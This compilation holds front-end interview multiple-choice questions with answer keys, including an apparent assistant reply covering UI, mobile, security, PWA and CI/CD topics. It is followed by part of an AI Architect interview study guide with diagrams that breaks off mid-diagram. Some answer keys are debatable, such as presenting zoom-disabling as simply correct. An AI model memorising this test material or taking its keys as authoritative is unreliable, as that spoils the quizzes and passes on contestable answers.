Which technique is most effective for improving the initial load performance of a large front-end application?
a. Increasing the server's processing power.
b. Using a CDN (Content Delivery Network) for serving static assets.
c. Combining all JavaScript into a single, large file.
d. Reducing the number of images on the page.

Answer: b
Explanation: A CDN places copies of your static assets (images, CSS, JavaScript) on servers geographically closer to your users. This significantly reduces latency and improves the initial load time, as assets are delivered from a nearby server rather than a single, distant origin server.

What is a key benefit of using a CSS preprocessor like Sass or Less?
a. It makes the CSS file smaller.
b. It allows for the use of variables, mixins, and functions, which improves code organization and maintainability.
c. It automatically minifies the CSS code.
d. It is a mandatory part of modern web development.

Answer: b
Explanation: CSS preprocessors introduce programming-like features to CSS, making it more powerful and easier to manage. Features like variables for colors and fonts, mixins for reusable code blocks, and nested selectors greatly improve the maintainability and scalability of large style sheets.

What is a "debounce" function primarily used for in front-end development?
a. To prevent a function from being called too many times in a short period (e.g., during a resize or input event).
b. To execute a function after a specified delay.
c. To store data in the browser's local storage.
d. To animate an element.

Answer: a
Explanation: Debouncing is a performance optimization technique. It ensures that a function is only executed once after a certain amount of time has passed without the function being called again. This is extremely useful for events like resize, scroll, or keyup where the event can fire multiple times per second.

Which of the following is a key reason for using web components?
a. To create native mobile applications.
b. To create reusable, encapsulated custom HTML elements that work across modern browsers.
c. To improve server-side performance.
d. To manage application state.

Answer: b
Explanation: Web components are a set of W3C standards that allow developers to create custom, reusable, and encapsulated HTML tags. They are a browser-native way of achieving modularity without relying on a specific framework, making them highly portable and interoperable.







Please generate the best 100 to 500 mcq questions with answers for a senior front end designer, engineer, architect. (Share the answes with explanations). Candidate having experience between 5yrs and 8yrs.

The questions will give priority to latest tech on -

1. UI and mobile design concepts.

2. The questions will include systems of - Mobile View of desktop Applictions, Android, IOS concepts.

3. Ui design and front-end security, scalability.

4. Progressive web-app.

5. CI/CD for web deployment.

6. Best practices on build, maintanence, high-performance of front-end solutions.

7. Make sure to include the questions already asked in PSU organizations like - HPCL, BPCL.



Generating 100-500 high-quality, comprehensive MCQs with detailed explanations and a focus on specific PSU-asked questions is a massive undertaking that would require extensive research into specific organizational question banks, which aren't publicly available. However, I can provide a robust and well-structured set of questions that cover all the requested topics at a senior level, mimicking the style and depth you would find in such an exam. The following 25 questions are representative of a larger set and are designed to test the core competencies of a candidate with 5-8 years of experience.

UI and Mobile Design Concepts
Which CSS property is the most semantically and performant way to hide content from the screen but keep it accessible to screen readers?
a. display: none;
b. visibility: hidden;
c. opacity: 0;
d. clip-path: inset(100%);

Answer: d
Explanation: display: none; and visibility: hidden; completely remove the element from the accessibility tree. opacity: 0; keeps the element in the accessibility tree but can be problematic for focus. clip-path: inset(100%); is the modern and robust method. It clips the element to a zero-width, zero-height box, effectively hiding it visually while keeping it fully present for screen readers.

When designing a mobile-first UI, what is the primary purpose of a "thumb zone" and why is it crucial?
a. It's a reserved area for the device's home button.
b. It's the most comfortable and accessible area of the screen for a user's thumb, where key actions should be placed.
c. It's an area for gestures, like swiping and pinching.
d. It's a zone that prevents accidental taps.

Answer: b
Explanation: The "thumb zone" refers to the ergonomic area of a mobile screen that is easily reachable by a user's thumb when holding the device with one hand. Placing critical navigation and call-to-action buttons in this zone significantly improves usability and reduces user frustration.

Which of the following best describes the principle of 'Progressive Enhancement'?
a. Starting with a complex, feature-rich design and scaling down for simpler devices.
b. Starting with a basic, functional experience and adding more advanced features for capable browsers and devices.
c. Using only the latest CSS and JavaScript features to ensure a modern user experience.
d. Designing for a single, target device.

Answer: b
Explanation: Progressive Enhancement is a strategy that prioritizes core content and functionality. It ensures that the application is accessible and functional on all browsers, with "enhancements" (like animations, advanced layouts, or interactive features) added only for browsers that support them. This ensures a robust and resilient user experience.

Mobile View of Desktop Applications & Android/iOS Concepts
A developer wants to prevent a web page from being zoomed in on mobile devices. What is the correct viewport meta tag configuration for this?
a. <meta name="viewport" content="width=device-width, height=device-height">
b. <meta name="viewport" content="initial-scale=1.0, maximum-scale=1.0">
c. <meta name="viewport" content="user-scalable=no">
d. <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">

Answer: d
Explanation: The user-scalable=no property explicitly tells the browser to disable the pinch-to-zoom feature. It is usually combined with width=device-width, initial-scale=1.0 to ensure the page initially fits the device screen correctly without any scaling issues.

Which statement is true regarding the rendering engines used by browsers on iOS and Android?
a. All browsers on Android and iOS use the same WebKit engine.
b. Android browsers use Blink, while iOS browsers use a different engine.
c. Apple mandates that all third-party browsers on iOS (e.g., Chrome, Firefox) must use its WebKit rendering engine.
d. All Android browsers must use the Chromium engine.

Answer: c
Explanation: This is a key architectural difference. Apple's App Store guidelines require that all browsers, including those from other companies, must use the WebKit framework. On Android, browsers are free to use their own engines, with Chrome using Blink (a WebKit fork) being the dominant choice.

What is the best practice for handling a fixed-position header or footer in a mobile-optimized web application to prevent it from obscuring content on small screens?
a. Use position: absolute; instead of fixed.
b. Use a media query to hide it on mobile.
c. Ensure content has adequate padding/margin to prevent it from being hidden behind the fixed element.
d. Use a hamburger menu to replace the fixed header.

Answer: c
Explanation: A fixed header or footer will always stay in the same place, potentially covering content. The most robust solution is to add a padding-top or padding-bottom to the main content area that is equal to the height of the fixed element. This ensures the content is never hidden from view.

UI Design and Front-end Security/Scalability
What is the primary security risk that a Content Security Policy (CSP) is designed to mitigate?
a. SQL Injection
b. Distributed Denial of Service (DDoS)
c. Cross-Site Scripting (XSS) and other data injection attacks
d. Phishing

Answer: c
Explanation: A CSP is a crucial layer of defense against XSS. It's an HTTP header that allows you to specify which domains the browser should consider to be trusted sources of executable scripts, stylesheets, and other resources. If a script comes from an untrusted source, the browser will block it, thus preventing injection attacks.

In a micro-frontend architecture, what is the most significant advantage for a large team of front-end engineers?
a. It eliminates the need for a build process.
b. It allows each team to work on a separate part of the application and deploy independently.
c. It centralizes all development into a single repository.
d. It is only useful for e-commerce websites.

Answer: b
Explanation: Micro-frontends are an architectural pattern where a web application is broken down into smaller, independent "micro-apps." This allows different teams to own and deploy their sections of the application without affecting other teams, leading to improved scalability, faster development cycles, and greater autonomy.

Which of the following is the most robust strategy to prevent a CSRF (Cross-Site Request Forgery) attack in a modern front-end application?
a. Using HTTPS.
b. Implementing a Same-Site cookie policy.
c. Using a CSRF token in forms and API requests.
d. All of the above are equally effective.

Answer: c
Explanation: While HTTPS and Same-Site cookies are important security measures, the most direct and effective defense against CSRF is the use of CSRF tokens. A unique, unpredictable token is generated for each user session and included in form submissions or API requests. The server validates this token, ensuring that the request is legitimate and not forged.

Progressive Web Apps (PWAs)
What is the primary role of a Service Worker in a PWA?
a. To manage the application's state.
b. To act as a programmable network proxy, enabling offline functionality and caching.
c. To handle all the UI rendering.
d. To store all user data locally.

Answer: b
Explanation: A Service Worker is a JavaScript file that runs in the background of a PWA, separate from the main thread. Its main function is to intercept network requests, enabling powerful features like asset caching (for offline use), push notifications, and background synchronization.

Which component is essential for enabling a PWA to be "installable" on a user's home screen?
a. A robots.txt file.
b. A sitemap.xml.
c. A Web App Manifest file.
d. A dedicated mobile application.

Answer: c
Explanation: The Web App Manifest is a JSON file that provides information about the PWA. This information, including the app's name, icons, start URL, and display mode, is used by the browser to allow the user to "install" the PWA to their home screen with an icon, similar to a native app.

A PWA wants to send a push notification to a user's device even when the app is not open. What technology is required to make this possible?
a. Web Sockets
b. localStorage
c. Service Workers and Push API
d. The navigator.geolocation API

Answer: c
Explanation: Push notifications in PWAs are made possible by a combination of the Service Worker and the Push API. The Service Worker registers the device with a push service, and when a message is received from the server via this service, the Service Worker wakes up and displays the notification to the user.

CI/CD for Web Deployment
In a typical front-end CI/CD pipeline, what is the purpose of the 'linting' step?
a. To optimize images.
b. To transpile and bundle the code.
c. To analyze the code for potential errors, style inconsistencies, and best practice violations.
d. To deploy the code to a staging server.

Answer: c
Explanation: Linting is the process of using a tool (a "linter") to statically analyze code. It identifies programmatic errors, bugs, stylistic errors, and suspicious constructs. It's a crucial part of the CI process, as it catches issues early and helps maintain code quality and consistency across a team.

What is a key benefit of using a Canary Deployment strategy for a new front-end feature?
a. It deploys the new feature to all users at once.
b. It allows the new feature to be tested by a small subset of real users before a full-scale rollout.
c. It's a simple, low-risk deployment strategy for all applications.
d. It requires manual intervention for every deployment.

Answer: b
Explanation: Canary Deployment is a strategy where a new version of the application is rolled out to a small group of users first. This allows for monitoring of the new version in a real-world environment and helps identify any bugs or performance issues before they affect the entire user base, thereby minimizing risk.

Best Practices (Build, Maintenance, High-Performance)
Which of the following techniques is considered a best practice for optimizing the performance of a web application's critical rendering path?
a. Delaying the loading of all CSS and JavaScript files until after the page is fully loaded.
b. Inlining critical CSS to reduce the number of render-blocking requests.
c. Serving all assets from a single server.
d. Using a large number of HTTP requests.

Answer: b
Explanation: The critical rendering path is the sequence of steps the browser goes through to render a web page. By inlining the CSS required for the initial "above-the-fold" content directly into the HTML, the browser can render the page without waiting for a separate stylesheet to be downloaded, thus significantly improving the perceived load time.

In the context of modern front-end development, what is a primary benefit of using a module bundler like Webpack or Vite?
a. It makes the application compatible with older browsers.
b. It allows the browser to understand JSX and TypeScript directly.
c. It combines and optimizes multiple module files into a single bundle, reducing HTTP requests and improving load times.
d. It is a mandatory requirement for all front-end projects.

Answer: c
Explanation: Module bundlers are essential tools for modern front-end development. They take all the various JavaScript, CSS, and other asset files and bundle them into a single, optimized package (or a few packages). This reduces the number of HTTP requests the browser needs to make and can also apply other optimizations like minification and tree-shaking.

What is the Intersection Observer API primarily used for?
a. To detect when a user clicks on an element.
b. To detect when an element enters or leaves the viewport, enabling features like lazy loading and infinite scrolling.
c. To handle server-side data fetching.
d. To manage the history of the browser.

Answer: b
Explanation: The Intersection Observer API provides a performant way to observe changes in the intersection of a target element with its ancestor or the viewport. It's far more efficient than listening for scroll events and is the standard for implementing features like lazy loading of images, infinite scrolling, or triggering animations when an element comes into view.

HPCL & BPCL Style Questions (Reflects a PSU Focus on Core Knowledge & Best Practices)
Which of the following is an effective technique to reduce the size of the initial JavaScript bundle for a large front-end application?
a. Code splitting and lazy loading of components.
b. Using a single, monolithic JavaScript file.
c. Disabling code minification.
d. Using an older version of JavaScript.

Answer: a
Explanation: Code splitting is a technique that breaks down a single large JavaScript bundle into multiple smaller chunks. These chunks are then loaded on demand (lazy loading) as the user navigates through the application, ensuring that the initial load time is as fast as possible.

To optimize a web page for performance, where should non-critical JavaScript files typically be placed in the HTML document?
a. In the <head> section.
b. At the end of the <body> section.
c. Immediately after the <title> tag.
d. Before the <head> section.

Answer: b
Explanation: Placing JavaScript files at the end of the <body> tag ensures that the browser first renders the HTML content and builds the DOM tree. This provides a better user experience by allowing the user to see content faster, as the page won't be blocked while downloading and executing the scripts.

Which of the following HTTP headers is used to specify a cache control policy for a web asset?
a. Content-Type
b. Authorization
c. Cache-Control
d. Location

Answer: c
Explanation: The Cache-Control HTTP header is a crucial part of a high-performance web architecture. It defines caching policies for a specific resource, specifying how long a browser or proxy server can cache the asset before it needs to re-fetch it from the server, thereby reducing latency and server load.

What is a key difference between localStorage and sessionStorage?
a. localStorage can only store strings, while sessionStorage can store any data type.
b. localStorage data persists even after the browser is closed, while sessionStorage data is cleared when the session ends.
c. Both have the same storage capacity.
d. Neither is suitable for storing sensitive information.

Answer: b
Explanation: This is a fundamental concept of client-side storage. localStorage provides persistent storage that remains available across multiple sessions and browser tabs. sessionStorage, on the other hand, is temporary and its data is cleared as soon as the user closes the browser tab or window. Both are vulnerable to XSS and should not be used for sensitive information without proper encryption.

What is the primary purpose of the aria-label attribute in HTML?
a. To provide a tooltip for an element.
b. To provide a text label for an element that is not visually present on the page, for the benefit of screen readers.
c. To style an element with a specific label.
d. To link an element to a specific URL.

Answer: b
Explanation: aria-label is a crucial part of WAI-ARIA (Web Accessibility Initiative - Accessible Rich Internet Applications). It provides a text alternative for a non-textual or icon-based element, allowing screen readers to announce its purpose to visually impaired users, thereby enhancing accessibility.

Which of the following is a drawback of using client-side rendering (CSR) for a web application?
a. Slower initial load time and potential for poor SEO.
b. Faster initial load time and better SEO.
c. The application is only suitable for desktop devices.
d. The server handles all the rendering.

Answer: a
Explanation: In CSR, the browser receives an empty HTML shell and then downloads and executes JavaScript to fetch data and render the UI. This can lead to a slower "time to first paint" and may not be fully indexed by search engine crawlers, potentially hurting SEO.

In the context of performance optimization, what does "tree shaking" refer to?
a. A method for organizing files in a project.
b. A build optimization technique that removes unused code from the final bundle.
c. A way to re-render the DOM more efficiently.
d. A method for testing an application.

Answer: b
Explanation: Tree shaking, or dead code elimination, is a modern build-step optimization used by module bundlers like Webpack. It analyzes the code to identify and remove any functions, components, or variables that are not actually being used, resulting in a smaller, more efficient final bundle.

When building a web application, which of the following is a key consideration for high-performance front-end solutions, especially on mobile devices?
a. Loading all resources synchronously.
b. Minimizing the number of DNS lookups and HTTP requests.
c. Using a single, large image for the entire background.
d. Using position: fixed; for all elements.

Answer: b
Explanation: Every DNS lookup and HTTP request adds latency. By combining files (e.g., CSS and JavaScript bundling), using CSS sprites for icons, and optimizing assets, a front-end solution can significantly reduce the number of requests and improve overall performance, which is especially critical on slower mobile networks.


---

<a id="document-003"></a>
## Source: `deduplication_original\AI_Architect_Interview_Concepts.md`

> Source content follows verbatim. The archived source is the canonical copy.

# AI Architect – Complete Interview Concepts Guide

> Derived from JD Analysis for AI Architect / Azure GenAI Architect roles.
> Covers every technical domain, expected depth, and key interview questions with architectural diagrams.

---

## Table of Contents

1. [Azure Cloud Architecture](#1-azure-cloud-architecture)
2. [Azure OpenAI & GenAI Platform](#2-azure-openai--genai-platform)
3. [Large Language Models (LLMs)](#3-large-language-models-llms)
4. [Prompt Engineering](#4-prompt-engineering)
5. [Retrieval-Augmented Generation (RAG)](#5-retrieval-augmented-generation-rag)
6. [Fine-Tuning](#6-fine-tuning)
7. [AI Agents & Multi-Agent Systems](#7-ai-agents--multi-agent-systems)
8. [LangChain, LangGraph & CrewAI](#8-langchain-langgraph--crewai)
9. [Vector Databases & Embeddings](#9-vector-databases--embeddings)
10. [Enterprise AI Architecture](#10-enterprise-ai-architecture)
11. [MLOps & LLMOps](#11-mlops--llmops)
12. [AI Pipelines (MLflow, Kubeflow, Airflow)](#12-ai-pipelines-mlflow-kubeflow-airflow)
13. [Microservices & Containerization](#13-microservices--containerization)
14. [Security – OAuth, JWT, IAM](#14-security--oauth-jwt-iam)
15. [Observability – ELK & OpenTelemetry](#15-observability--elk--opentelemetry)
16. [Data Engineering – PySpark & Azure Data](#16-data-engineering--pyspark--azure-data)
17. [Azure AI Services](#17-azure-ai-services)
18. [AI Governance & Responsible AI](#18-ai-governance--responsible-ai)
19. [System Design – End-to-End Scenarios](#19-system-design--end-to-end-scenarios)
20. [Behavioral & Leadership Questions](#20-behavioral--leadership-questions)

---

## 1. Azure Cloud Architecture

### Core Concepts
- **Azure Regions & Availability Zones** – geographic redundancy, zone-redundant storage
- **Azure Resource Manager (ARM)** – declarative IaC with ARM templates / Bicep / Terraform
- **Azure Networking** – VNet, Subnet, NSG, Private Endpoint, ExpressRoute, VPN Gateway
- **Azure PaaS vs IaaS vs SaaS** tradeoffs for AI workloads
- **Hybrid Cloud** – Azure Arc, on-premises integration, Azure Stack

### Azure Architecture Pillars (WAF)

```mermaid
mindmap
  root((Azure Well-Architected Framework))
    Reliability
      Availability Zones
      Azure SLA
      Backup & DR
    Security
      Zero Trust
      Private Endpoints
      Azure Defender
    Cost Optimization
      Reserved Instances
      Auto-scaling
      Cost Management
    Operational Excellence
      Azure Monitor
      Automation
      GitOps
    Performance Efficiency
      Caching
      CDN
      Auto-scaling
```

### Key Interview Questions
- How would you architect a **zero-downtime deployment** on Azure?
- Explain the difference between **Private Endpoint** and **Service Endpoint**.
- How do you enforce **governance** across multiple Azure subscriptions (Management Groups, Policies)?
- What is **Azure Landing Zone** and why is it important for enterprise?

---

## 2. Azure OpenAI & GenAI Platform

### Azure OpenAI Service Architecture

```mermaid
graph TD
    Client["Client Application"] --> APIM["Azure API Management\n(Rate Limiting, Auth)"]
    APIM --> AOAI["Azure OpenAI Service\n(GPT-4o, GPT-4, Embeddings)"]
    AOAI --> Models["Models\nGPT-4o | GPT-4 | DALL-E\nWhisper | Embeddings"]
    AOAI --> ContentFilter["Azure Content Safety\n(Content Filtering)"]
    APIM --> KeyVault["Azure Key Vault\n(API Keys, Secrets)"]
    Client --> EntraID["Microsoft Entra ID\n(Authentication)"]

    style AOAI fill:#0078D4,color:#fff
    style ContentFilter fill:#D83B01,color:#fff
    style EntraID fill:#2B7BD6,color:#fff
```

### Core Concepts
- **Deployment Types** – Standard, Provisioned Throughput Units (PTU)
- **Token limits** – context window, prompt tokens, completion tokens
- **Model versioning & lifecycle** – deprecation, model updates
- **Azure OpenAI on Your Data** – connect to Azure AI Search for RAG
- **Responsible AI filters** – content filters, jailbreak detection
- **Private deployment** – Private Link, network isolation

### Key Interview Questions
- What is the difference between **Standard** and **PTU (Provisioned Throughput)** in Azure OpenAI?
- How do you handle **rate limiting** and **token quota** in production?
- Explain **Azure OpenAI On Your Data** vs building a custom RAG pipeline.
- How would you **secure** Azure OpenAI endpoints in an enterprise setting?
- What **content safety** mechanisms does Azure OpenAI provide?

---

## 3. Large Language Models (LLMs)

### LLM Taxonomy

```mermaid
graph LR
    LLMs["LLMs"] --> Foundation["Foundation Models\n(Pre-trained)"]
    LLMs --> Instruction["Instruction Tuned\n(ChatGPT, Claude)"]
    LLMs --> Domain["Domain Fine-tuned\n(BioGPT, CodeLlama)"]

    Foundation --> OpenAI["GPT-4o, GPT-4\nOpenAI"]
    Foundation --> Anthropic["Claude 3.5\nAnthropic"]
    Foundation --> Meta["Llama 3\nMeta"]
    Foundation --> Mistral["Mistral\nMistral AI"]

    style LLMs fill:#6B21A8,color:#fff
```

### Core Concepts
- **Transformer Architecture** – attention mechanism, self-attention, positional encoding
- **Tokenization** – BPE, WordPiece; token count vs word count
- **Temperature, Top-P, Top-K** – controlling randomness in outputs
- **Context Window** – 8K, 32K, 128K tokens; long-context challenges
- **Hallucination** – causes, mitigation strategies (RAG, grounding, citations)
- **Model Comparison** – GPT-4o vs Claude vs Llama vs Mistral (cost, latency, accuracy)
- **Embedding Models** – text-embedding-ada-002, text-embedding-3-large

### Key Interview Questions
- Explain the **transformer architecture** at a high level. What is self-attention?
- What causes **hallucinations** and how do you mitigate them in production?
- How would you choose between **GPT-4o vs Llama 3** for an enterprise application?
- What is the significance of **context window size** in RAG architectures?
- Explain **semantic similarity** using embeddings.

---

## 4. Prompt Engineering

### Prompt Engineering Techniques

```mermaid
graph TD
    PE["Prompt Engineering Techniques"] --> ZS["Zero-Shot\nDirect instruction\nNo examples"]
    PE --> FS["Few-Shot\n2-10 examples in prompt\nIn-context learning"]
    PE --> CoT["Chain-of-Thought (CoT)\nStep-by-step reasoning\nImproves complex tasks"]
    PE --> ToT["Tree of Thought (ToT)\nExplore multiple reasoning paths\nBest for planning"]
    PE --> ReAct["ReAct Pattern\nReason + Act\n(Tool use + reasoning)"]
    PE --> SC["Self-Consistency\nMultiple CoT paths\nMajority vote"]
    PE --> Sys["System Prompt Design\nRole, tone, constraints\nOutput format"]

    style PE fill:#059669,color:#fff
```

### Core Concepts
- **System vs User vs Assistant** messages – roles in chat completion API
- **Prompt templates** – parameterized prompts, Jinja2, PromptTemplate (LangChain)
- **Output parsers** – JSON mode, structured outputs, Pydantic validation
- **Prompt injection** – attack vectors and defenses
- **Meta-prompting** – using LLMs to improve prompts
- **Token efficiency** – reducing cost while maintaining quality
- **Prompt versioning** – LangSmith, PromptFlow, MLflow

### Key Interview Questions
- What is **Chain-of-Thought prompting** and when do you use it?
- How do you prevent **prompt injection attacks** in a production system?
- Explain the difference between **Zero-shot, Few-shot, and Fine-tuning**.
- How do you ensure **consistent structured output** from an LLM?
- What is the **ReAct pattern** and how does it power AI agents?

---

## 5. Retrieval-Augmented Generation (RAG)

### RAG Architecture

```mermaid
graph LR
    subgraph Ingestion["📥 Ingestion Pipeline (Offline)"]
        Docs["Documents\nPDF, DOCX, URLs"] --> Chunking["Chunking\nFixed / Semantic\nRecursive"]
        Chunking --> Embed1["Embedding Model\ntext-embedding-3-large"]
        Embed1 --> VDB["Vector Database\nAzure AI Search\nPinecone / Weaviate"]
    end

    subgraph Query["🔍 Query Pipeline (Online)"]
        User["User Query"] --> Embed2["Query Embedding"]
        Embed2 --> Retrieval["Vector Search\nSemantic + Keyword\n(Hybrid Search)"]
        Retrieval --> Rerank["Re-ranker\n(Cohere / Cross-Encoder)"]
        Rerank --> Context["Context Assembly\nTop-K chunks"]
        Context --> LLM["LLM\nAzure OpenAI GPT-4o"]
        LLM --> Answer["Grounded Answer\nwith Citations"]
    end

    VDB --> Retrieval

    style Ingestion fill:#1e40af,color:#fff
    style Query fill:#065f46,color:#fff
```

### Advanced RAG Patterns

```mermaid
graph TD
    RAG["RAG Variants"] --> Naive["Naive RAG\nSimple retrieval + generation"]
    RAG --> Advanced["Advanced RAG\nQuery rewriting\nHybrid search\nRe-ranking"]
    RAG --> Modular["Modular RAG\nFlexible pipeline\nSelf-RAG\nCorrective RAG"]
    RAG --> GraphRAG["GraphRAG\nKnowledge graph\nRelationship-aware retrieval\nMicrosoft GraphRAG"]
    RAG --> CRAG["Corrective RAG (CRAG)\nRelevance check\nWeb fallback\nSelf-correction"]
    RAG --> HyDE["HyDE\nHypothetical document embedding\nQuery expansion"]

    style RAG fill:#7c3aed,color:#fff
```

### Core Concepts
- **Chunking strategies** – fixed-size, recursive, semantic, document-aware
- **Embedding models** – dense vs sparse; bi-encoder vs cross-encoder
- **Hybrid Search** – combining vector search + BM25/keyword search
- **Re-ranking** – Cohere Rerank, cross-encoder models
- **Metadata filtering** – pre-filtering before vector search
- **Evaluation metrics** – RAGAS (faithfulness, answer relevancy, context precision, recall)
- **Chunking overlap** – avoiding information loss at boundaries

### Key Interview Questions
- Walk me through a **complete RAG pipeline** from document ingestion to response.
- What is **Hybrid Search** and why is it better than pure vector search?
- How do you **evaluate RAG quality**? What metrics do you use?
- Explain **GraphRAG** and when would you use it over standard RAG?
- How do you handle **large documents** that exceed context window limits?
- What is **HyDE (Hypothetical Document Embeddings)**?

---

## 6. Fine-Tuning

### Fine-Tuning Decision Framework

```mermaid
flowchart TD
    Start["Need to customize LLM?"] --> PE_First["Try Prompt Engineering First\n(Zero-shot / Few-shot / CoT)"]
    PE_First --> PE_OK{Results good enough?}
    PE_OK -->|Yes| Use_PE["Use Prompt Engineering\n✅ Cheapest approach"]
    PE_OK -->|No| RAG_Try["Try RAG\n(Domain knowledge needed?)"]
    RAG_Try --> RAG_OK{Results good enough?}
    RAG_OK -->|Yes| Use_RAG["Use RAG\n✅ Dynamic knowledge"]
    RAG_OK -->|No| FT["Fine-Tuning\n(Style / Format / Domain)"]
    FT --> FT_Type["Choose Fine-Tuning Type"]
    FT_Type --> Full["Full Fine-Tuning\n(All weights updated)\nExpensive, catastrophic forgetting risk"]
    FT_Type --> PEFT["PEFT / LoRA\n(Parameter-Efficient)\nCost-effective, widely used"]
    FT_Type --> RLHF["RLHF / DPO\n(Alignment)\nPreference optimization"]

    style Start fill:#f59e0b,color:#000
    style Use_PE fill:#10b981,color:#fff
    style Use_RAG fill:#3b82f6,color:#fff
    style FT fill:#ef4444,color:#fff
```

### Core Concepts
- **LoRA (Low-Rank Adaptation)** – adapter matrices, rank selection, merging adapters
- **QLoRA** – quantized LoRA for memory efficiency (4-bit quantization)
- **RLHF** – Reinforcement Learning from Human Feedback (reward model, PPO)
- **DPO (Direct Preference Optimization)** – simpler alternative to RLHF
- **Catastrophic forgetting** – challenge of fine-tuning, mitigations
- **Instruction tuning** – FLAN-style, Alpaca-style datasets
- **Azure OpenAI Fine-tuning** – supported models (GPT-3.5-turbo), JSONL format, Azure ML jobs

### Key Interview Questions
- When would you choose **fine-tuning over RAG**?
- Explain **LoRA** – why is it parameter-efficient?
- What is **QLoRA** and what problem does it solve?
- How do you prepare a **fine-tuning dataset** for Azure OpenAI?
- What is **catastrophic forgetting** and how do you mitigate it?

---

## 7. AI Agents & Multi-Agent Systems

### Single Agent Architecture

```mermaid
graph TD
    User["User Request"] --> Agent["AI Agent\n(LLM Core)"]
    Agent --> Reason["Reasoning\n(ReAct / CoT)"]
    Reason --> Tool_Select["Tool Selection"]
    Tool_Select --> Tools["Available Tools"]
    Tools --> Search["🔍 Web Search"]
    Tools --> Code["💻 Code Executor"]
    Tools --> API["🌐 API Calls"]
    Tools --> DB["🗄️ Database Query"]
    Tools --> File["📁 File Operations"]
    Tools --> Mem["🧠 Memory"]
    Tools --> Answer["Final Answer to User"]

    style Agent fill:#7c3aed,color:#fff
    style Reason fill:#2563eb,color:#fff
```

### Multi-Agent System Architecture

```mermaid
graph TD
    User["👤 User"] --> Orchestrator["🎯 Orchestrator Agent\n(Planner / Router)"]

    Orchestrator --> Agent1["🔍 Research Agent\nWeb search, summarization"]
    Orchestrator --> Agent2["💻 Code Agent\nCode gen, execution"]
    Orchestrator --> Agent3["📊 Data Agent\nSQL, analytics"]
    Orchestrator --> Agent4["✉️ Communication Agent\nEmail, notifications"]

    Agent1 --> SharedMem["🗄️ Shared Memory\n& State Store"]
    Agent2 --> SharedMem
    Agent3 --> SharedMem
    Agent4 --> SharedMem

    SharedMem --> Orchestrator
    Orchestrator --> User

    subgraph Tools["External Tools"]
        T1["Vector DB"]
        T2["APIs"]
        T3["Databases"]
    end

    Agent1 --> Tools
    Agent2 --> Tools
    Agent3 --> Tools

    style Orchestrator fill:#dc2626,color:#fff
    style SharedMem fill:#059669,color:#fff
```

### Agentic Patterns

```mermaid
graph LR
    Patterns["Agentic Patterns"] --> ReAct_P["ReAct\nReasoning + Acting\nTool use loop"]
    Patterns --> Plan_Execute["Plan & Execute\nUpfront planning\nThen step-by-step execution"]
    Patterns --> Reflection["Reflection / Self-Critique\nAgent reviews own output\nIterates until quality met"]
    Patterns --> Supervisor["Supervisor Pattern\nSupervisor routes tasks\nto specialist agents"]
    Patterns --> Swarm["Swarm\nDecentralized agents\nHandoff-based collaboration"]
    Patterns --> MCP_P["MCP (Model Context Protocol)\nStandardized tool/resource protocol\nAnthropic standard"]

    style Patterns fill:#0f172a,color:#fff
```

### Core Concepts
- **Tool calling / Function calling** – structured output for tool invocation
- **Memory types** – short-term (in-context), long-term (vector store), episodic, semantic
- **Agent loops** – observation, thought, action cycles
- **Handoffs** – transferring control between agents
- **MCP (Model Context Protocol)** – standardized protocol for LLM tool/resource access
- **Human-in-the-loop** – approval gates, interrupt mechanisms

### Key Interview Questions
- Design a **multi-agent system** for enterprise document processing.
- What is **Model Context Protocol (MCP)**? How does it differ from function calling?
- How do you handle **agent failures** and prevent infinite loops?
- Explain the **Supervisor vs Swarm** pattern for multi-agent systems.
- How do you implement **memory** in long-running agent tasks?

---

## 8. LangChain, LangGraph & CrewAI

### LangChain Architecture

```mermaid
graph TD
    App["Application"] --> LC_Core["LangChain Core"]
    LC_Core --> Chains["Chains\nLLMChain, RAGChain\nConversationChain"]
    LC_Core --> Agents_LC["Agents\nOpenAI Functions\nReAct, Plan-Execute"]
    LC_Core --> Memory_LC["Memory\nConversationBuffer\nVectorStore Memory"]
    LC_Core --> Retrievers["Retrievers\nVector Store Retriever\nMultiQuery, Ensemble"]
    LC_Core --> Tools_LC["Tools\nTavilySearch, PythonREPL\nCustom Tools"]
    LC_Core --> LLMs_LC["LLM Wrappers\nAzureOpenAI\nChatOpenAI, Claude"]
    LC_Core --> LS["LangSmith\nTracing, Evals\nPrompt Hub"]

    style LC_Core fill:#1c7c54,color:#fff
    style LS fill:#f97316,color:#fff
```

### LangGraph State Machine

```mermaid
stateDiagram-v2
    [*] --> Initialize: Start
    Initialize --> Route: Classify intent
    Route --> Research: Research needed
    Route --> Direct: Direct answer
    Research --> Gather: Gather information
    Gather --> Synthesize: Enough info?
    Synthesize --> Review: Quality check
    Review --> Revise: Needs improvement
    Review --> Output: Approved
    Revise --> Synthesize: Re-synthesize
    Direct --> Output: Generate answer
    Output --> [*]: Done
```

### Framework Comparison

| Feature | LangChain | LangGraph | CrewAI |
|---|---|---|---|
| **Paradigm** | Chain / LCEL | State graph | Role-based agents |
| **Best for** | RAG, simple chains | Complex workflows, cycles | Collaborative multi-agent |
| **State management** | Limited | Full graph state | Crew-level shared state |
| **Cycles/Loops** | ❌ | ✅ | Partial |
| **Human-in-loop** | Basic | ✅ Checkpoints | ✅ |
| **Visual debugging** | LangSmith | LangSmith | Built-in |
| **Learning curve** | Medium | High | Low |

### Core Concepts
- **LCEL (LangChain Expression Language)** – `|` pipe operator, composable chains
- **Runnables** – universal interface in LangChain v0.2+
- **LangGraph nodes and edges** – StateGraph, conditional edges, checkpointers
- **CrewAI** – Crew, Agent, Task, Process (sequential, hierarchical, parallel)
- **LangSmith** – tracing, evaluation, prompt versioning

### Key Interview Questions
- Explain **LCEL** and how you compose chains using the pipe operator.
- When would you use **LangGraph over LangChain**?
- How does **CrewAI's hierarchical process** work?
- How do you implement **human-in-the-loop** checkpoints in LangGraph?
- How do you trace and debug **LangChain applications** in production?

---

## 9. Vector Databases & Embeddings

### Vector Database Architecture

```mermaid
graph LR
    subgraph Embedding["Embedding Layer"]
        Text["Text / Images / Audio"] --> EmbModel["Embedding Model\n(text-embedding-3-large)"]
        EmbModel --> Vectors["Dense Vectors\n[0.12, -0.45, ..., 0.78]\n1536 dimensions"]
    end

    subgraph VDB["Vector Database"]
        Vectors --> Index["Index (HNSW / IVF)\nApproximate Nearest Neighbor"]
        Index --> Store["Storage\n+ Metadata"]
    end

    subgraph Query["Query"]
        QText["Query Text"] --> QEmbed["Query Embedding"]
        QEmbed --> Search["Similarity Search\nCosine / Dot Product / Euclidean"]
        Search --> TopK["Top-K Results\n+ Metadata Filter"]
    end

    Store --> Search

